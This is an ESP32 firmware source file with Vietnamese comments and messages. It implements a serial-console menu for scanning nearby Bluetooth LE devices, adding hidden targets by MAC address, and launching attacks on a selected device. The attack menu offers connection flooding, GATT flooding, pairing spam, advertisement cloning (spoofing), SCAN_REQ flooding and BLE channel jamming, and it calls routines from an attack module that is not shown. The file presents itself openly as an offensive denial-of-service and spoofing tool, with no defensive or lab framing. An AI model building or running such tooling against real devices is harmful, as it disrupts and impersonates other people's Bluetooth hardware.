#include <ctype.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "esp_log.h"
#include "sdkconfig.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

#if CONFIG_ESP_CONSOLE_USB_SERIAL_JTAG
#include "driver/usb_serial_jtag.h"
#include "driver/usb_serial_jtag_vfs.h"
#else
#include "driver/uart.h"
#endif

#include "ble_conn.h"
#include "ble_scan.h"
#include "ble_attack.h"

static const char *TAG = "MAIN";

#define SCAN_DURATION_MS    5000
#define CONNECT_TIMEOUT_MS  10000
#define MENU_LINE_MAX       32

/* ================================================================== */
/* Phần BLE peripheral (giữ nguyên)                                    */
/* ================================================================== */
static void on_ble_receive(const uint8_t *data, size_t len)
{
    ESP_LOGI(TAG, "Nhận %u byte: %.*s", (unsigned)len, (int)len, (const char *)data);

    char reply[96];
    int n = snprintf(reply, sizeof(reply), "ESP32 da nhan: %.*s",
                     (int)(len > 64 ? 64 : len), (const char *)data);
    ble_conn_send((const uint8_t *)reply,
                  (size_t)(n < (int)sizeof(reply) ? n : (int)sizeof(reply) - 1));
}

static void on_ble_state(bool connected)
{
    ESP_LOGI(TAG, "Laptop %s", connected ? "ĐÃ KẾT NỐI" : "ĐÃ NGẮT KẾT NỐI");
}

/* ================================================================== */
/* Console I/O                                                         */
/* ================================================================== */
static void console_input_init(void)
{
#if CONFIG_ESP_CONSOLE_USB_SERIAL_JTAG
    usb_serial_jtag_driver_config_t cfg = USB_SERIAL_JTAG_DRIVER_CONFIG_DEFAULT();
    ESP_ERROR_CHECK(usb_serial_jtag_driver_install(&cfg));
    usb_serial_jtag_vfs_use_driver();
#else
    ESP_ERROR_CHECK(uart_driver_install(CONFIG_ESP_CONSOLE_UART_NUM, 256, 0, 0, NULL, 0));
#endif
}

static bool console_read_char(char *c, uint32_t timeout_ms)
{
#if CONFIG_ESP_CONSOLE_USB_SERIAL_JTAG
    return usb_serial_jtag_read_bytes(c, 1, pdMS_TO_TICKS(timeout_ms)) == 1;
#else
    return uart_read_bytes(CONFIG_ESP_CONSOLE_UART_NUM, c, 1, pdMS_TO_TICKS(timeout_ms)) == 1;
#endif
}

static void console_read_line(char *buf, size_t size)
{
    size_t len = 0;
    while (1)
    {
        char c;
        if (!console_read_char(&c, 100))
            continue;
        if (c == '\r' || c == '\n')
        {
            if (len == 0)
                continue;
            printf("\n");
            break;
        }
        if ((c == '\b' || c == 0x7F) && len > 0)
        {
            len--;
            printf("\b \b");
        }
        else if (isprint((unsigned char)c) && len < size - 1)
        {
            buf[len++] = c;
            putchar(c);
        }
        fflush(stdout);
    }
    buf[len] = '\0';
}

/* ================================================================== */
/* Menu chính                                                          */
/* ================================================================== */
static void print_addr(const uint8_t a[6])
{
    printf("%02X:%02X:%02X:%02X:%02X:%02X",
           a[5], a[4], a[3], a[2], a[1], a[0]);
}

static void print_help(void)
{
    printf("\n");
    printf("==================== MENU BLE ====================\n");
    printf("  s       : Quét thiết bị BLE xung quanh (%d giây)\n", SCAN_DURATION_MS / 1000);
    printf("  l       : Xem lại danh sách thiết bị\n");
    printf("  t       : Nhập địa chỉ MAC thủ công (thiết bị đang ẩn)\n");
    printf("  c N     : Kết nối tới thiết bị số N\n");
    printf("  a N     : Tấn công thiết bị số N (chọn kiểu)\n");
    printf("  d       : Ngắt kết nối thiết bị đang chọn\n");
    printf("  i       : Trạng thái kết nối hiện tại\n");
    printf("  h       : Hiện menu này\n");
    printf("==================================================\n");
}

static void print_device_list(void)
{
    int count = ble_scan_get_count();
    if (count == 0)
    {
        printf("Danh sách trống. Gõ 's' để quét.\n");
        return;
    }

    printf("\n------------- Tìm thấy %d thiết bị BLE -------------\n", count);
    for (int i = 0; i < count; i++)
    {
        ble_scan_device_t d;
        if (!ble_scan_get_device(i, &d))
            continue;

        char display[40];
        if (d.name[0])
        {
            snprintf(display, sizeof(display), "%s", d.name);
        }
        else if (d.mfg_company != 0xFFFF)
        {
            const char *mfg = ble_scan_mfg_name(d.mfg_company);
            if (mfg)
                snprintf(display, sizeof(display), "[%s]", mfg);
            else
                snprintf(display, sizeof(display), "[MFG:0x%04X]", d.mfg_company);
        }
        else if (d.svc_uuid16 != 0)
        {
            snprintf(display, sizeof(display), "[SVC:0x%04X]", d.svc_uuid16);
        }
        else
        {
            snprintf(display, sizeof(display), "(không tên)");
        }

        printf("%3d. %-24s [", i + 1, display);
        print_addr(d.addr);
        printf("]  %4d dBm%s\n", d.rssi,
               d.connectable ? "" : "  (không kết nối được)");
    }
    printf("----------------------------------------------------\n");
    printf("Gõ 'c N' để kết nối, 'a N' để tấn công.\n");
}

static void print_status(void)
{
    printf("Laptop (peripheral): %s\n",
           ble_conn_is_connected() ? "đã kết nối" : "chưa kết nối");

    ble_scan_device_t d;
    if (ble_scan_get_connected_device(&d))
    {
        printf("Thiết bị đã chọn   : %s [", d.name[0] ? d.name : "(không tên)");
        print_addr(d.addr);
        printf("]\n");
    }
    else
    {
        printf("Thiết bị đã chọn   : chưa có\n");
    }
}

static void do_scan(void)
{
    printf("Đang quét %d giây...\n", SCAN_DURATION_MS / 1000);
    esp_err_t err = ble_scan_start(SCAN_DURATION_MS);
    if (err != ESP_OK)
    {
        printf("Quét lỗi: %s\n", esp_err_to_name(err));
        return;
    }
    print_device_list();
}

static void do_connect(int number)
{
    int count = ble_scan_get_count();
    if (number < 1 || number > count)
    {
        printf("Số không hợp lệ (1..%d).\n", count);
        return;
    }
    if (ble_scan_is_connected())
    {
        printf("Đang kết nối thiết bị khác, gõ 'd' để ngắt trước.\n");
        return;
    }

    ble_scan_device_t d;
    ble_scan_get_device(number - 1, &d);
    printf("Đang kết nối tới %d. %s [", number, d.name[0] ? d.name : "?");
    print_addr(d.addr);
    printf("] ...\n");

    esp_err_t err = ble_scan_connect(number - 1, CONNECT_TIMEOUT_MS);
    printf(err == ESP_OK ? ">>> KẾT NỐI THÀNH CÔNG\n"
                         : ">>> Kết nối thất bại: %s\n", esp_err_to_name(err));
}

/* ================================================================== */
/* Nhập MAC thủ công                                                   */
/* ================================================================== */
static bool parse_mac(const char *str, uint8_t out[6])
{
    unsigned int b[6];
    if (sscanf(str, "%x:%x:%x:%x:%x:%x",
               &b[0], &b[1], &b[2], &b[3], &b[4], &b[5]) != 6)
        return false;
    for (int i = 0; i < 6; i++)
    {
        if (b[i] > 0xFF) return false;
        out[5 - i] = (uint8_t)b[i];
    }
    return true;
}

static void do_add_target(void)
{
    printf("Nhập địa chỉ MAC (VD: 6D:28:16:79:8B:97): ");
    fflush(stdout);
    char line[MENU_LINE_MAX + 8];
    console_read_line(line, sizeof(line));

    uint8_t addr[6];
    if (!parse_mac(line, addr))
    {
        printf("Sai định dạng. Cần XX:XX:XX:XX:XX:XX\n");
        return;
    }

    printf("Loại địa chỉ? 0=Public, 1=Random [1]: ");
    fflush(stdout);
    char tbuf[4];
    console_read_line(tbuf, sizeof(tbuf));
    uint8_t addr_type = (tbuf[0] == '0') ? 0 : 1;

    int idx = ble_scan_add_manual(addr, addr_type, NULL);
    if (idx < 0)
    {
        printf("Danh sách đầy (tối đa %d).\n", BLE_SCAN_MAX_DEVICES);
        return;
    }
    printf(">>> Đã thêm thiết bị số %d. Dùng 'a %d' để tấn công.\n",
           idx + 1, idx + 1);
}

/* ================================================================== */
/* Menu tấn công                                                       */
/* ================================================================== */

/* Task phụ: phát hiện nhấn phím để dừng attack */
static void attack_stop_watcher(void *arg)
{
    char c;
    while (ble_attack_is_running())
    {
        if (console_read_char(&c, 200))
        {
            ble_attack_stop();
            break;
        }
    }
    vTaskDelete(NULL);
}

static void do_attack(int number)
{
    int count = ble_scan_get_count();
    if (number < 1 || number > count)
    {
        printf("Số không hợp lệ (1..%d).\n", count);
        return;
    }

    ble_scan_device_t d;
    ble_scan_get_device(number - 1, &d);

    printf("\n=== Tấn công thiết bị %d: %s [", number,
           d.name[0] ? d.name : "(không tên)");
    print_addr(d.addr);
    printf("] ===\n");
    printf("  1. Connection Flood  (kết nối/ngắt liên tục)\n");
    printf("  2. GATT Flood        (spam đọc/ghi GATT)\n");
    printf("  3. Pair Spam         (ghép đôi liên tục)\n");
    printf("  4. Adv Clone         (giả mạo quảng bá)\n");
    printf("  5. Scan Flood        (spam SCAN_REQ)\n");
    printf("  6. BLE Jam           (bão hoà kênh ADV)\n");
    printf("  0. Quay lại\n");
    printf("Chọn: ");
    fflush(stdout);

    char line[MENU_LINE_MAX];
    console_read_line(line, sizeof(line));
    int choice = atoi(line);

    if (choice < 1 || choice > 6)
    {
        printf("Quay lại menu chính.\n");
        return;
    }

    /* Tạo task phụ để lắng nghe phím dừng */
    xTaskCreate(attack_stop_watcher, "atk_stop", 2048, NULL, 6, NULL);

    ble_attack_stats_t stats = {0};

    switch (choice)
    {
    case 1:
        ble_attack_conn_flood(number - 1, &stats);
        break;
    case 2:
        ble_attack_gatt_flood(number - 1, &stats);
        break;
    case 3:
        ble_attack_pair_spam(number - 1, &stats);
        break;
    case 4:
        ble_attack_adv_clone(number - 1);
        break;
    case 5:
        ble_attack_scan_flood(&stats);
        break;
    case 6:
        ble_attack_ble_jam(&stats);
        break;
    }
}

/* ================================================================== */
/* Menu task                                                           */
/* ================================================================== */
static void menu_task(void *arg)
{
    char line[MENU_LINE_MAX];

    console_input_init();
    vTaskDelay(pdMS_TO_TICKS(1500));
    print_help();

    while (1)
    {
        printf("\n> ");
        fflush(stdout);
        console_read_line(line, sizeof(line));

        /* Lấy lệnh (ký tự đầu) và tham số số (nếu có) */
        char cmd = tolower((unsigned char)line[0]);
        const char *p = line + 1;
        while (*p == ' ')
            p++;
        int num = atoi(p);

        switch (cmd)
        {
        case 's':
            do_scan();
            break;
        case 'l':
            print_device_list();
            break;
        case 't':
            do_add_target();
            break;
        case 'c':
            if (num < 1)
                printf("Dùng: c <số>  (ví dụ: c 3)\n");
            else
                do_connect(num);
            break;
        case 'a':
            if (num < 1)
                printf("Dùng: a <số>  (ví dụ: a 3)\n");
            else
                do_attack(num);
            break;
        case 'd':
            if (ble_scan_disconnect() == ESP_OK)
                printf("Đã gửi yêu cầu ngắt kết nối.\n");
            else
                printf("Chưa kết nối thiết bị nào.\n");
            break;
        case 'i':
            print_status();
            break;
        case 'h':
        case '?':
            print_help();
            break;
        default:
            if (isdigit((unsigned char)cmd))
            {
                /* Gõ số trực tiếp -> kết nối nhanh */
                do_connect(atoi(line));
            }
            else
            {
                printf("Lệnh không hợp lệ. Gõ 'h' để xem menu.\n");
            }
            break;
        }
    }
}

/* ================================================================== */
void app_main(void)
{
    const ble_conn_config_t cfg = {
        .device_name = "ESP32-S3-BLE",
        .on_receive  = on_ble_receive,
        .on_state    = on_ble_state,
    };
    ESP_ERROR_CHECK(ble_conn_init(&cfg));

    xTaskCreate(menu_task, "menu", 4096, NULL, 5, NULL);

    uint32_t counter = 0;
    char msg[48];
    while (1)
    {
        if (ble_conn_is_ready())
        {
            snprintf(msg, sizeof(msg), "Hello laptop #%lu\n", (unsigned long)counter++);
            ble_conn_send_str(msg);
        }
        vTaskDelay(pdMS_TO_TICKS(2000));
    }
}
